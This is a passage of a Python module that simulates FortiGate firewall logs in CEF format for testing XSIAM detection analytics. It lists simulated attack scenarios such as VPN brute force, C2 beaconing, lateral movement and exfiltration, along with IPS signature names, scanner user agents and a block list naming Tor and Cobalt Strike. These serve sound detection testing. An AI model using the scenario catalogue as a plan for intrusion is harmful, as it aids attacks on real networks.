# modules/fortinet_fortigate.py
# Simulates Fortinet FortiGate logs in CEF syslog format for XSIAM detection testing.
# XIF: FortiGate_1_3.xif  —  dataset: fortinet_fortigate_raw
#
# FortiOS Log Reference: https://docs.fortinet.com/document/fortigate/7.4.4/fortios-log-message-reference
#
# XDM key field mappings (FortiGate_1_3.xif):
#   src/spt/shost/suser                     → xdm.source.*
#   dst/dpt/dhost/duser                     → xdm.target.*
#   out / in                                → xdm.source/target.sent_bytes
#   FTNTFGTsentpkt / FTNTFGTrcvdpkt        → xdm.source/target.sent_packets
#   FTNTFGTduration                         → xdm.event.duration (×1000 ms)
#   FTNTFGTpolicyname/profile/applist/      → xdm.network.rule (array join)
#     policyid/shaping policyid
#   FTNTFGTattack/virus/vulnname/threattype → xdm.alert.original_threat_name
#   FTNTFGTattackid/virusid/vulnid/cveid   → xdm.alert.original_threat_id
#   FTNTFGTviruscat                         → xdm.alert.category
#   FTNTFGTCRlevel / FTNTFGTseverity        → xdm.alert.severity
#   FTNTFGTref                              → xdm.alert.description
#   FTNTFGTincidentserialno                 → xdm.alert.original_alert_id
#   FTNTFGTlogdesc                          → xdm.alert.subcategory
#   FTNTFGTqname/qtype/qclass              → xdm.network.dns.*
#   FTNTFGThttpmethod / FTNTFGThttpcode    → xdm.network.http.*
#   FTNTFGTreferralurl                      → xdm.network.http.referrer
#   request (+ dhost + dpt)                → xdm.network.http.url / xdm.target.url
#   requestContext / FTNTFGTcatdesc         → xdm.network.http.url_category
#   FTNTFGTforwardedfor                     → xdm.network.http.http_header (X-Forwarded-For)
#   FTNTFGTcipher / FTNTFGTtlsver          → xdm.network.tls.cipher/version
#   FTNTFGTscertcname / FTNTFGTscertissuer → xdm.network.tls.server*
#   FTNTFGTccertissuer                      → xdm.network.tls.client_certificate.issuer
#   FTNTFGTfilehash (len 32=md5, 64=sha256)→ xdm.target.file.md5 / sha256
#   FTNTFGTfiletype / fname / fsize         → xdm.target.file.*
#   FTNTFGTtunnelip / FTNTFGTassignip      → xdm.intermediate.*
#   FTNTFGTtunnelid / FTNTFGTvpntunnel     → xdm.intermediate.host.*
#   FTNTFGTxauthuser / FTNTFGTxauthgroup   → xdm.intermediate.user.*
#   act / FTNTFGTsslaction / FTNTFGTutmaction → xdm.observer.action
#   outcome / FTNTFGTresult                 → xdm.event.outcome
#   reason / FTNTFGTerror / FTNTFGTerror_num → xdm.event.outcome_reason
#   FTNTFGTsubtype                          → xdm.event.type / operation_sub_type
#   FTNTFGTlogid                            → xdm.event.id
#   FTNTFGTosname / FTNTFGTdstosname       → xdm.source/target.host.os
#   FTNTFGTsrccountry/city/srcregion       → xdm.source.location.*
#   FTNTFGTdstcountry/city/dstregion       → xdm.target.location.*
#   FTNTFGTapp + FTNTFGTappid              → xdm.target.application.name
#   FTNTFGTappcat                           → xdm.network.application_protocol_category
#   FTNTFGTapprisk                          → part of xdm.alert.severity
#   FTNTFGTgroup / FTNTFGTadgroup          → xdm.source.user.groups
#   FTNTFGTvd                               → xdm.source.user.domain (VDOM)
#   FTNTFGTfctuid                           → xdm.source.user.identifier
#   FTNTFGTsrcuuid                          → xdm.source.host.device_id
#   FTNTFGTsrcmac / FTNTFGTmastersrcmac    → xdm.source.host.mac_addresses + xdm.source.interface
#   FTNTFGTdstmac / FTNTFGTmasterdstmac    → xdm.target.host.mac_addresses + xdm.target.interface
#   FTNTFGTsrchwvendor / FTNTFGTmanuf      → xdm.source.host.manufacturer
#   FTNTFGTdsthwvendor                      → xdm.target.host.manufacturer
#   dvchost / deviceExternalId              → xdm.observer.name / unique_identifier
#   cefDeviceVersion                        → xdm.observer.version
#   externalId                              → xdm.network.session_id
#   sourceTranslatedAddress                 → included in src IP array
#   FTNTFGTnat / FTNTFGTsaddr              → included in src IP array
#   cat (numeric FortiGuard category ID)    → xdm.observer.type (URL category label)
#   sproc                                   → xdm.source.process.name
#   fname                                   → xdm.source.process.executable.filename
#   requestClientApplication               → xdm.source.user_agent

from integrations.org import ORG, ORG_UPPER
import random
import time
import uuid
import hashlib
from ipaddress import ip_network, AddressValueError

try:
    from modules.session_utils import (get_random_user, find_user_by_ip, rand_ip_from_network, host_mac,
                                       stable_vpn_ip, stable_mail_servers, weighted_destination,
                                       novel_country_vpn_ip, tor_vpn_ip, random_external_ip,
                                       rare_external_ip, rare_internal_host, rare_domain, ip_country,
                                       vpn_username, impossible_travel_ips, correlated_or_random_user)
    from modules import resolver
    from modules import threat_domains
    from modules import mgmt_plane
except ImportError:
    from session_utils import (get_random_user, find_user_by_ip, rand_ip_from_network, host_mac,
                               stable_vpn_ip, stable_mail_servers, weighted_destination,
                                       novel_country_vpn_ip, tor_vpn_ip, random_external_ip,
                                       rare_external_ip, rare_internal_host, rare_domain, ip_country,
                                       vpn_username, impossible_travel_ips, correlated_or_random_user)
    import resolver
    import mgmt_plane
    import threat_domains
# Module identity
NAME        = "Fortinet FortiGate"
DESCRIPTION = "Simulates Fortinet FortiGate traffic, UTM, and event logs in CEF syslog format."
XSIAM_PARSER = "fortinet_fortigate_raw"
CONFIG_KEY   = "fortinet_config"
SOURCE_IDENTIFIER = "af01292940d7426594d3d3e55ae17ee0"   # Cribl generic UUID -> <vendor>_<product>_raw
XSIAM_VENDOR = "Fortinet"
XSIAM_PRODUCT = "Fortigate"

# Single source of truth for threat event names and their default weights.
# Used as the fallback in _generate_threat_log and by get_threat_names().
# Add new entries here when adding a new dispatch case in _generate_threat_log.
#
# analytic: True  → event is expected to trigger an XSIAM Third-Party FW analytic
# analytic: False → event is realistic but won't fire a dedicated XSIAM alert
# xsiam_alert:    → name of the matching XSIAM analytics alert (or None)
_NON_ANALYTIC_PREFIX = "[Non-Analytic] "
_DEFAULT_THREAT_EVENTS = [
    {"event": "ips",                   "weight": 18, "analytic": False,
     "xsiam_alert": None},
    {"event": "antivirus",             "weight": 15, "analytic": False,
     "xsiam_alert": None},
    {"event": "webfilter_block",       "weight": 12, "analytic": False,
     "xsiam_alert": None},
    {"event": "large_upload",          "weight": 8,  "analytic": True,
     "xsiam_alert": "Large Upload (HTTPS)"},
    # Same exfil to an HTTPS service on a non-standard port -> the Low-severity
    # "Large Upload (HTTPS) to non-standard port" variation.
    {"event": "large_upload_nonstd_port", "weight": 2, "analytic": True,
     "xsiam_alert": "Large Upload (HTTPS)"},
    {"event": "port_scan",             "weight": 8,  "analytic": True,
     "xsiam_alert": "Suspicious port scan"},
    {"event": "waf_attack",            "weight": 6,  "analytic": False,
     "xsiam_alert": None},
    {"event": "dos_anomaly",           "weight": 4,  "analytic": False,
     "xsiam_alert": None},
    {"event": "dlp_block",             "weight": 4,  "analytic": False,
     "xsiam_alert": None},
    {"event": "auth_brute_force",      "weight": 7,  "analytic": False,
     "xsiam_alert": None},
    # vpn_brute_force / vpn_impossible_travel REBUILT 2026-09-17 (see generators).
    # Every FortiGate VPN event also now reaches XSIAM with a BARE username and a
    # country label that matches its IP — both were silencing all VPN analytics.
    {"event": "vpn_brute_force",       "weight": 6,  "analytic": True,
     "xsiam_alert": "VPN login Brute-Force attempt"},
    {"event": "vpn_impossible_travel", "weight": 3,  "analytic": True,
     "xsiam_alert": "Impossible traveler - VPN"},
    {"event": "vpn_password_spray",    "weight": 3,  "analytic": True,
     "xsiam_alert": "VPN Login Password Spray"},
    {"event": "lateral_movement",      "weight": 5,  "analytic": True,
     "xsiam_alert": "Failed Connections"},
    {"event": "tor_connection",        "weight": 3,  "analytic": True,
     "xsiam_alert": "Recurring access to rare IP"},
    {"event": "dns_c2_beacon",         "weight": 3,  "analytic": True,
     "xsiam_alert": "Abnormal Recurring Communications to a Rare Domain"},
    {"event": "server_outbound_http",  "weight": 2,  "analytic": True,
     "xsiam_alert": "Recurring access to rare IP"},
    {"event": "rdp_lateral",           "weight": 2,  "analytic": True,
     "xsiam_alert": "Rare RDP session to a remote host"},
    {"event": "app_control_block",     "weight": 2,  "analytic": False,
     "xsiam_alert": None},
    # Analytic successors to webfilter_block / app_control_block, NEW 2026-09-17.
    # The originals stay as genuine vendor noise: a BLOCK means no communication
    # happened, which is the opposite of what these detectors look for.
    {"event": "rare_domain_communication", "weight": 4, "analytic": True,
     "xsiam_alert": "Abnormal Communication to a Rare Domain"},
    {"event": "torrent_client",        "weight": 3,  "analytic": True,
     "xsiam_alert": "A Torrent client was detected on a host"},
    {"event": "vpn_tor_login",         "weight": 3,  "analytic": True,
     "xsiam_alert": "Recurring access to rare IP"},
    {"event": "smb_new_host_lateral",  "weight": 4,  "analytic": True,
     "xsiam_alert": "Rare SMB session to a remote host"},
    {"event": "smb_rare_file_transfer","weight": 3,  "analytic": True,
     "xsiam_alert": "Rare SMB session to a remote host"},
    {"event": "smb_share_enumeration", "weight": 5,  "analytic": True,
     "xsiam_alert": "Rare SMB session to a remote host"},
    {"event": "rare_external_rdp",     "weight": 2,  "analytic": True,
     "xsiam_alert": "Rare RDP session to a remote host"},
    {"event": "smtp_spray",            "weight": 2,  "analytic": True,
     "xsiam_alert": "Spam Bot Traffic"},
    {"event": "smtp_large_exfil",      "weight": 2,  "analytic": True,
     "xsiam_alert": "Large Upload (SMTP)"},
    # "Large Upload (FTP)" is a real third-party-firewall analytic, though it is missing
    # from the published Third-Party Firewalls list.
    {"event": "ftp_large_exfil",       "weight": 2,  "analytic": True,
     "xsiam_alert": "Large Upload (FTP)"},
    {"event": "ddns_connection",       "weight": 2,  "analytic": True,
     "xsiam_alert": "Recurring rare domain access to dynamic DNS domain"},
    {"event": "large_download",        "weight": 3,  "analytic": False,
     "xsiam_alert": None},
    {"event": "dns_tunneling",         "weight": 3,  "analytic": False,
     "xsiam_alert": None},
    {"event": "reverse_ssh_tunnel",    "weight": 2,  "analytic": True,
     "xsiam_alert": "Uncommon SSH session was established"},
    {"event": "ldap_recon",            "weight": 3,  "analytic": False,
     "xsiam_alert": None},
    {"event": "vpn_abnormal_os",       "weight": 2,  "analytic": True,
     "xsiam_alert": "VPN access with an abnormal operating system"},
    {"event": "vpn_new_country_login", "weight": 3,  "analytic": True,
     "xsiam_alert": "First successful VPN access from a country in organization"},
    # external_port_scan is realistic perimeter traffic but NOT a "Port Scan" analytic:
    # that detector profiles YOUR endpoints ("The endpoint connected, or attempted to
    # connect, to multiple privileged ports"), and an internet scanner hitting the WAN is
    # not one of them. It was claimed analytic with xsiam_alert "Port Scan" and could
    # never fire that way. Relabelled [Non-Analytic]; the internal port_scan threat is
    # the one that exercises the detector.
    {"event": "external_port_scan",    "weight": 3,  "analytic": False,
     "xsiam_alert": None},
    {"event": "new_admin_behavior",    "weight": 3,  "analytic": True,
     "xsiam_alert": "New Administrative Behavior"},
    # Tier 1-3 detectors added 2026-09-18.
    {"event": "port_sweep",            "weight": 5,  "analytic": True,
     "xsiam_alert": "Port Sweep"},
    {"event": "dc_smb_outbound",       "weight": 3,  "analytic": True,
     "xsiam_alert": "Suspicious SMB connection from domain controller"},
    {"event": "new_ftp_server",        "weight": 2,  "analytic": True,
     "xsiam_alert": "New FTP Server"},
    {"event": "rare_appid",            "weight": 3,  "analytic": True,
     "xsiam_alert": "Rare AppID usage to a rare destination"},
    {"event": "abnormal_rdp_rare_host","weight": 2,  "analytic": True,
     "xsiam_alert": "Abnormal RDP session to a remote host from a rarely seen host"},
    {"event": "rare_smtp_session",     "weight": 2,  "analytic": True,
     "xsiam_alert": "Rare SMTP/S Session"},
    # Management plane (2026-10-19, gocortexio advisory corpus MANAGEMENT patterns).
    # No shipped Cortex analytic covers device administration: hunting / correlation.
    {"event": "mgmt_admin_unexpected_source", "weight": 1, "analytic": False, "xsiam_alert": None},
    {"event": "mgmt_config_route_change",     "weight": 1, "analytic": False, "xsiam_alert": None},
    {"event": "mgmt_logging_suppressed",      "weight": 1, "analytic": False, "xsiam_alert": None},
    {"event": "mgmt_config_harvest",          "weight": 1, "analytic": False, "xsiam_alert": None},
    {"event": "snmp_unexpected_source",       "weight": 1, "analytic": False, "xsiam_alert": None},
]

# --- Display-name mapping (same pattern as checkpoint_firewall.py) ---
_EVENT_DISPLAY_NAMES = {}   # event_key → display_name
_DISPLAY_TO_EVENT    = {}   # display_name → event_key  (reverse lookup)
for _e in _DEFAULT_THREAT_EVENTS:
    _key  = _e["event"]
    # The "[Non-Analytic] " display prefix is retired: non-analytic threats are simply
    # not offered on demand (modules/threat_catalog.py). Old prefixed names still resolve.
    _name = _key
    _DISPLAY_TO_EVENT[_NON_ANALYTIC_PREFIX + _key] = _key
    _EVENT_DISPLAY_NAMES[_key]  = _name
    _DISPLAY_TO_EVENT[_name]    = _key
    _DISPLAY_TO_EVENT[_key]     = _key      # also accept raw key for back-compat


def get_threat_names():
    """Return every threat name in _DEFAULT_THREAT_EVENTS (analytic or not).

    get_threat_info() carries the analytic flag and target alert; only analytic threats
    are offered for on-demand firing (modules/threat_catalog.py)."""
    return [_EVENT_DISPLAY_NAMES[e["event"]] for e in _DEFAULT_THREAT_EVENTS]


def get_threat_info():
    """Return full metadata for each threat event (name, analytic flag, XSIAM alert).

    Returns a list of dicts with keys: event, display_name, analytic, xsiam_alert, weight.
    """
    return [
        {
            "event":        e["event"],
            "display_name": _EVENT_DISPLAY_NAMES[e["event"]],
            "analytic":     e.get("analytic", True),
            "xsiam_alert":  e.get("xsiam_alert"),
            "weight":       e["weight"],
        }
        for e in _DEFAULT_THREAT_EVENTS
    ]


last_threat_event_time = 0

# Static data constants
_FIRST_OCTETS = [45, 52, 54, 62, 80, 91, 104, 142, 176, 185, 193, 194, 212, 213]

# Syslog PRI: facility local7 (23×8=184) + informational (6) = 190
# FortiGate default syslog facility is local7.
_SYSLOG_PRI = 190

# CEF severity aligned with XIF cef_pri_level mapping
_SEVERITY_MAP = {
    "debug":       "1",
    "information": "2",
    "notice":      "3",
    "warning":     "4",
    "error":       "5",
    "critical":    "6",
    "alert":       "7",
    "emergency":   "8",
}

_BROWSER_UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
]
_SUSPICIOUS_UA = [
    "curl/7.81.0", "python-requests/2.31.0", "Wget/1.21.4",
    "Go-http-client/1.1", "masscan/1.3", "zgrab/0.x",
]

_TLS_CIPHERS = [
    "TLS_AES_256_GCM_SHA384", "TLS_CHACHA20_POLY1305_SHA256",
    "TLS_AES_128_GCM_SHA256", "ECDHE-RSA-AES256-GCM-SHA384",
    "ECDHE-RSA-AES128-GCM-SHA256", "ECDHE-ECDSA-AES256-GCM-SHA384",
]
_TLS_VERSIONS = ["TLSv1.3", "TLSv1.2", "TLSv1.2"]  # weighted toward 1.2

_TLS_ISSUERS = [
    "CN=DigiCert Global CA G2,O=DigiCert Inc,C=US",
    "CN=Let's Encrypt Authority X3,O=Let's Encrypt,C=US",
    "CN=GlobalSign Atlas R3 DV TLS CA 2023 Q3,O=GlobalSign nv-sa,C=BE",
    "CN=Sectigo RSA Domain Validation Secure Server CA,O=Sectigo Limited,L=Salford,C=GB",
]

# Real FortiGate IPS signatures with FortiGuard IDs, CVEs, categories, severity
_IPS_SIGNATURES = [
    {"name": "MS.SMB.Server.EternalBlue.Remote.Code.Execution",     "id": 10001, "cve": "CVE-2017-0144",  "category": "Exploit",          "severity": "critical"},
    {"name": "Apache.Log4j.Error.Log.Remote.Code.Execution",        "id": 49040, "cve": "CVE-2021-44228", "category": "Exploit",          "severity": "critical"},
    {"name": "MS.Exchange.Server.ProxyLogon.Remote.Code.Execution",  "id": 49491, "cve": "CVE-2021-26855", "category": "Exploit",          "severity": "critical"},
    {"name": "OpenSSL.Heartbleed.Information.Disclosure",            "id": 20705, "cve": "CVE-2014-0160",  "category": "Exploit",          "severity": "high"},
    {"name": "Fortinet.SSL.VPN.Credential.Exposure",                 "id": 48457, "cve": "CVE-2018-13379", "category": "Exploit",          "severity": "critical"},
    {"name": "MS.RDP.Remote.Code.Execution.BlueKeep",               "id": 46655, "cve": "CVE-2019-0708",  "category": "Exploit",          "severity": "critical"},
    {"name": "MS.Windows.Print.Spooler.PrintNightmare",             "id": 49879, "cve": "CVE-2021-34527", "category": "Exploit",          "severity": "critical"},
    {"name": "HTTP.URI.SQL.Injection",                               "id": 9103,  "cve": None,             "category": "SQL.Injection",    "severity": "high"},
    {"name": "Web.Application.Cross.Site.Scripting",                "id": 9129,  "cve": None,             "category": "XSS",              "severity": "medium"},
    {"name": "NMAP.SYN.Scan",                                        "id": 35290, "cve": None,             "category": "Reconnaissance",   "severity": "medium"},
    {"name": "PHP.CGI.Argument.Injection",                           "id": 11223, "cve": "CVE-2012-1823",  "category": "Exploit",          "severity": "high"},
    {"name": "Shellshock.Bash.Code.Injection",                       "id": 19217, "cve": "CVE-2014-6271",  "category": "Exploit",          "severity": "critical"},
    {"name": "HTTP.Suspicious.User.Agent.String",                    "id": 32001, "cve": None,             "category": "Suspicious",       "severity": "medium"},
    {"name": "TCP.SYN.Flood",                                        "id": 7000,  "cve": None,             "category": "DoS",              "severity": "high"},
    {"name": "DNS.Zone.Transfer.AXFR.Request",                      "id": 7516,  "cve": None,             "category": "Reconnaissance",   "severity": "medium"},
]

# Real FortiGate app-control blocked applications with FortiGuard app IDs
_APP_CONTROL_BLOCKS = [
    {"app": "BitTorrent",           "appid": 15001, "category": "P2P", "risk": "high"},
    {"app": "Tor",                  "appid": 15565, "category": "Proxy",            "risk": "critical"},
    {"app": "TeamViewer",           "appid": 20306, "category": "Remote.Access",    "risk": "medium"},
    {"app": "Ultrasurf",            "appid": 16388, "category": "Proxy",            "risk": "high"},
    {"app": "CryptoMining.Generic", "appid": 46021, "category": "CryptoMining",     "risk": "high"},
    {"app": "Hola.VPN",             "appid": 48901, "category": "Proxy",            "risk": "high"},
    {"app": "AnyDesk",              "appid": 42030, "category": "Remote.Access",    "risk": "medium"},
    {"app": "Discord",              "appid": 36005, "category": "Collaboration",    "risk": "low"},
    {"app": "Telegram.Desktop",     "appid": 33491, "category": "Collaboration",    "risk": "low"},
    {"app": "Cobalt.Strike.Beacon", "appid": 48500, "category": "Malware.C2",       "risk": "critical"},
]

# FortiGuard URL category numeric IDs for the cat field → used by xdm.observer.type
_URL_CAT_BENIGN  = [30, 31, 34, 36, 37, 39, 41, 42, 46, 47, 49, 52, 81, 82]  # education, finance, health...
_URL_CAT_BLOCKED = [3, 4, 11, 14, 24, 26, 59, 61, 72, 83, 86, 96, 98, 99]   # hacking, malicious, proxy...

# FortiGuard web-filter category (id -> name), the subset used for benign sites.
# Numbers/names are the `get webfilter categories` list (FortiOS 7.4.5 snapshot).
_FG_WEBCAT_NAMES = {
    23: "Web-based Email", 24: "File Sharing and Storage", 25: "Streaming Media and Download",
    31: "Finance and Banking", 36: "News and Media", 37: "Social Networking",
    39: "Reference", 41: "Search Engines and Portals", 42: "Shopping", 49: "Business",
    52: "Information Technology", 69: "Instant Messaging", 75: "Internet Radio and TV",
    81: "Secure Websites", 82: "Content Servers", 89: "Auction", 95: "Online Meeting",
    100: "Artificial Intelligence Technology",
}
# App category -> web category, then per-app / per-domain overrides (most specific wins).
_WEBCAT_BY_APPCAT = {
    "Collaboration": 49, "Business": 49, "Cloud.IT": 52, "Cloud.Storage": 24, "Update": 52,
    "Social.Media": 37, "Video/Audio": 25, "Email": 23, "Shopping": 42,
    "General.Interest": 39, "AI": 100,
}
_WEBCAT_BY_APP = {
    "Google.Search": 41, "Bing": 41, "Zoom": 95, "Teams": 95, "Webex": 95, "Google.Meet": 95, "WhatsApp": 69,
    "Spotify": 75, "Microsoft.Telemetry": 52, "eBay": 89, "PayPal": 31, "Stripe": 31,
    "Intuit.QuickBooks": 31, "Okta": 52, "Microsoft.Authentication": 52,
}
_WEBCAT_BY_DOMAIN = {
    "weather.com": 36, "bbc.co.uk": 36, "cnn.com": 36, "nytimes.com": 36,
    "cdnjs.cloudflare.com": 82, f"git.{ORG}.com": 52, "one.one.one.one": 52,
    f"rdp-gw.{ORG}.com": 52, f"rdp.internal.{ORG}.local": 52,
}


def _webcat_for(domain, app_name, app_category):
    """(cat id, FortiGuard category name) a webfilter would assign this site."""
    host = str(domain or "").lower()
    best = None
    for suffix, cid in _WEBCAT_BY_DOMAIN.items():
        if host == suffix or host.endswith("." + suffix):
            if best is None or len(suffix) > len(best[0]):
                best = (suffix, cid)
    cid = (best[1] if best else _WEBCAT_BY_APP.get(app_name)
           or _WEBCAT_BY_APPCAT.get(app_category) or 81)
    return cid, _FG_WEBCAT_NAMES[cid]

# External country/city data for geo enrichment
_EXT_LOCATIONS = [
    {"country": "China",        "city": "Shanghai",   "region": "Shanghai"},
    {"country": "Russia",       "city": "Moscow",     "region": "Moscow"},
    {"country": "United States","city": "Ashburn",    "region": "Virginia"},
    {"country": "Netherlands",  "city": "Amsterdam",  "region": "North Holland"},
    {"country": "Germany",      "city": "Frankfurt",  "region": "Hesse"},
    {"country": "Brazil",       "city": "Sao Paulo",  "region": "Sao Paulo"},
    {"country": "India",        "city": "Mumbai",     "region": "Maharashtra"},
    {"country": "Romania",      "city": "Bucharest",  "region": "Ilfov"},
    {"country": "Ukraine",      "city": "Kyiv",       "region": "Kiev City"},
    {"country": "Singapore",    "city": "Singapore",  "region": "Central Singapore"},
]

_SRC_OS_WINDOWS = ["Windows 10", "Windows 11", "Windows Server 2019", "Windows Server 2022"]
_SRC_OS_SERVER  = ["Linux 5.4 (CentOS 7)", "Linux 5.15 (Ubuntu 22.04)", "Linux 4.18 (RHEL 8)", "Windows Server 2019", "Windows Server 2022"]

# Generic web/protocol identities: what FortiGate reports for a session to a site with
# no application signature of its own.
_GENERIC_APPS = [
    ("HTTPS.BROWSER", 40568, "Web.Client",     "medium"),
    ("HTTPS",         40568, "Network.Service", "low"),
    ("HTTP",          15893, "Network.Service", "low"),
]

# Named applications and the destination domains that ARE that application:
#   (app, category, risk, "domain-suffix domain-suffix ...")
# A named app is only ever reported for a destination that really is that app.
# Before 2026-11-15 every traffic event drew its app from an 8-entry list at random,
# so ~12% of generic web sessions (to ntp.org, ups.com, ubuntu mirrors...) were
# labelled Dropbox and the same share Zoom/Teams/Slack/Office365.
# IDs for the first seven names are the long-standing values; every other ID is a
# stable simulated one (crc32 of the name), not a FortiGuard signature number.
_SAAS_APPS = [
    # Microsoft 365 / identity / cloud
    ("Office365",              "Collaboration",  "low",    "outlook.office365.com office365.com office.com office.net outlook.com outlook.live.com"),
    ("Teams",                  "Collaboration",  "low",    "teams.microsoft.com teams.live.com"),
    ("Microsoft.OneDrive",     "Cloud.Storage",  "medium", f"{ORG}-my.sharepoint.com onedrive.live.com 1drv.com"),
    ("Microsoft.SharePoint",   "Collaboration",  "low",    "sharepoint.com"),
    ("Microsoft.Authentication","Cloud.IT",      "low",    "login.microsoftonline.com login.live.com"),
    ("Microsoft.Graph.API",    "Cloud.IT",       "low",    "graph.microsoft.com"),
    ("Microsoft.Azure.Portal", "Cloud.IT",       "low",    "portal.azure.com management.azure.com"),
    ("Microsoft.Telemetry",    "Network.Service","low",    "vortex.data.microsoft.com events.data.microsoft.com settings-win.data.microsoft.com"),
    ("Microsoft.Windows.Update","Update",        "low",    "windowsupdate.microsoft.com delivery.mp.microsoft.com"),
    ("Microsoft.VSCode.Update","Update",         "low",    "update.code.visualstudio.com"),
    ("Bing",                   "Web.Client",     "low",    "bing.com"),
    # Google
    ("Google.Search",          "Web.Client",     "low",    "www.google.com"),
    ("Gmail",                  "Email",          "low",    "mail.google.com"),
    ("Google.Docs",            "Collaboration",  "low",    "docs.google.com"),
    ("Google.Meet",            "Video/Audio",    "low",    "meet.google.com"),
    ("Google.Cloud.Console",   "Cloud.IT",       "low",    "console.cloud.google.com"),
    ("Google.API",             "Cloud.IT",       "low",    "googleapis.com"),
    ("Google.Chrome.Update",   "Update",         "low",    "dl.google.com update.googleapis.com"),
    ("YouTube",                "Video/Audio",    "medium", "youtube.com youtu.be"),
    # Meetings / chat / storage
    ("Zoom",                   "Video/Audio",    "low",    "zoom.us zoom.com"),
    ("Slack",                  "Collaboration",  "low",    "slack.com slack-edge.com"),
    ("Webex",                  "Video/Audio",    "low",    "webex.com"),
    ("Box",                    "Cloud.Storage",  "medium", "box.com boxcdn.net"),
    ("Dropbox",                "Cloud.Storage",  "medium", "dropbox.com dropboxapi.com dropboxusercontent.com"),
    ("WhatsApp",               "Collaboration",  "low",    "whatsapp.com"),
    # Work management / design
    ("Atlassian",              "Collaboration",  "low",    "atlassian.net atlassian.com"),
    ("Trello",                 "Collaboration",  "low",    "trello.com"),
    ("Bitbucket",              "Cloud.IT",       "low",    "bitbucket.org"),
    ("Asana",                  "Collaboration",  "low",    "asana.com"),
    ("Monday.com",             "Collaboration",  "low",    "monday.com"),
    ("Notion",                 "Collaboration",  "low",    "notion.so"),
    ("Miro",                   "Collaboration",  "low",    "miro.com"),
    ("Figma",                  "Collaboration",  "low",    "figma.com"),
    ("Adobe.Cloud",            "Cloud.IT",       "low",    "adobe.com adobe.io"),
    # Business systems
    ("Salesforce",             "Business",       "low",    "salesforce.com force.com"),
    ("Okta",                   "Cloud.IT",       "low",    "okta.com"),
    ("ServiceNow",             "Business",       "low",    "service-now.com servicenow.com"),
    ("Zendesk",                "Business",       "low",    "zendesk.com"),
    ("Workday",                "Business",       "low",    "workday.com"),
    ("DocuSign",               "Business",       "low",    "docusign.net docusign.com"),
    ("HubSpot",                "Business",       "low",    "hubspot.com"),
    ("Mailchimp",              "Business",       "low",    "mailchimp.com"),
    ("Intuit.QuickBooks",      "Business",       "low",    "intuit.com quickbooks.com"),
    ("SAP.Concur",             "Business",       "low",    "concursolutions.com concur.com"),
    ("ADP",                    "Business",       "low",    "adp.com"),
    ("BambooHR",               "Business",       "low",    "bamboohr.com"),
    ("Greenhouse",             "Business",       "low",    "greenhouse.io"),
    ("Expensify",              "Business",       "low",    "expensify.com"),
    ("Oracle.NetSuite",        "Business",       "low",    "netsuite.com"),
    ("Twilio",                 "Cloud.IT",       "low",    "twilio.com"),
    ("Stripe",                 "Business",       "low",    "stripe.com"),
    ("FedEx",                  "Business",       "low",    "fedex.com"),
    ("UPS",                    "Business",       "low",    "ups.com"),
    ("PayPal",                 "Business",       "low",    "paypal.com"),
    # Cloud / developer / operations
    ("GitHub",                 "Cloud.IT",       "low",    "github.com githubusercontent.com"),
    ("GitLab",                 "Cloud.IT",       "low",    "gitlab.com"),
    ("Amazon.S3",              "Cloud.IT",       "low",    "s3.us-east-1.amazonaws.com s3.amazonaws.com"),
    ("Amazon.AWS.Console",     "Cloud.IT",       "low",    "console.aws.amazon.com signin.aws.amazon.com"),
    ("Docker.Hub",             "Cloud.IT",       "low",    "docker.com docker.io"),
    ("npm",                    "Cloud.IT",       "low",    "npmjs.org npmjs.com"),
    ("PyPI",                   "Cloud.IT",       "low",    "pypi.org pythonhosted.org"),
    ("StackOverflow",          "Collaboration",  "low",    "stackoverflow.com"),
    ("JetBrains",              "Cloud.IT",       "low",    "jetbrains.com"),
    ("Datadog",                "Cloud.IT",       "low",    "datadoghq.com"),
    ("PagerDuty",              "Cloud.IT",       "low",    "pagerduty.com"),
    # Software updates / vendor services
    ("Apple.Update",           "Update",         "low",    "swscan.apple.com mesu.apple.com"),
    ("Mozilla.Update",         "Update",         "low",    "aus5.mozilla.org"),
    ("Ubuntu.Update",          "Update",         "low",    "archive.ubuntu.com security.ubuntu.com"),
    ("RedHat.Update",          "Update",         "low",    "cdn.redhat.com"),
    ("PaloAlto.Update",        "Update",         "low",    "updates.paloaltonetworks.com"),
    # Social / media / consumer web
    ("LinkedIn",               "Social.Media",   "medium", "linkedin.com"),
    ("Facebook",               "Social.Media",   "medium", "facebook.com"),
    ("Instagram",              "Social.Media",   "medium", "instagram.com"),
    ("Twitter",                "Social.Media",   "medium", "twitter.com x.com"),
    ("Reddit",                 "Social.Media",   "medium", "reddit.com"),
    ("Wikipedia",              "General.Interest","low",   "wikipedia.org"),
    ("Netflix",                "Video/Audio",    "medium", "netflix.com"),
    ("Spotify",                "Video/Audio",    "medium", "spotify.com"),
    ("Vimeo",                  "Video/Audio",    "medium", "vimeo.com"),
    ("Amazon",                 "Shopping",       "low",    "www.amazon.com"),
    ("eBay",                   "Shopping",       "low",    "ebay.com"),
    # Generative AI
    ("ChatGPT",                "AI",             "medium", "chatgpt.com openai.com"),
    ("Claude",                 "AI",             "medium", "claude.ai"),
    ("Google.Gemini",          "AI",             "medium", "gemini.google.com"),
    ("Microsoft.Copilot",      "AI",             "medium", "copilot.microsoft.com"),
    ("Perplexity",             "AI",             "medium", "perplexity.ai"),
]

# Fixed historical IDs (tenant data already carries them); the rest are derived.
_APP_FIXED_IDS = {"Office365": 41025, "Zoom": 43052, "Teams": 43119,
                  "Slack": 43156, "Dropbox": 18311}


def _build_app_catalog():
    import zlib
    by_name = {a[0]: a for a in _GENERIC_APPS}
    domain_app = {}
    for name, cat, risk, suffixes in _SAAS_APPS:
        appid = _APP_FIXED_IDS.get(name) or 10000 + zlib.crc32(name.encode()) % 40000
        by_name[name] = (name, appid, cat, risk)
        for s in suffixes.split():
            domain_app[s] = name
    return by_name, domain_app


# app name -> (app, appid, category, risk); destination suffix -> app name.
_BENIGN_APP_BY_NAME, _APP_BY_DOMAIN = _build_app_catalog()
_BENIGN_APPS = list(_BENIGN_APP_BY_NAME.values())


# One identity (id, category, default risk) per protocol app. Every generator used to
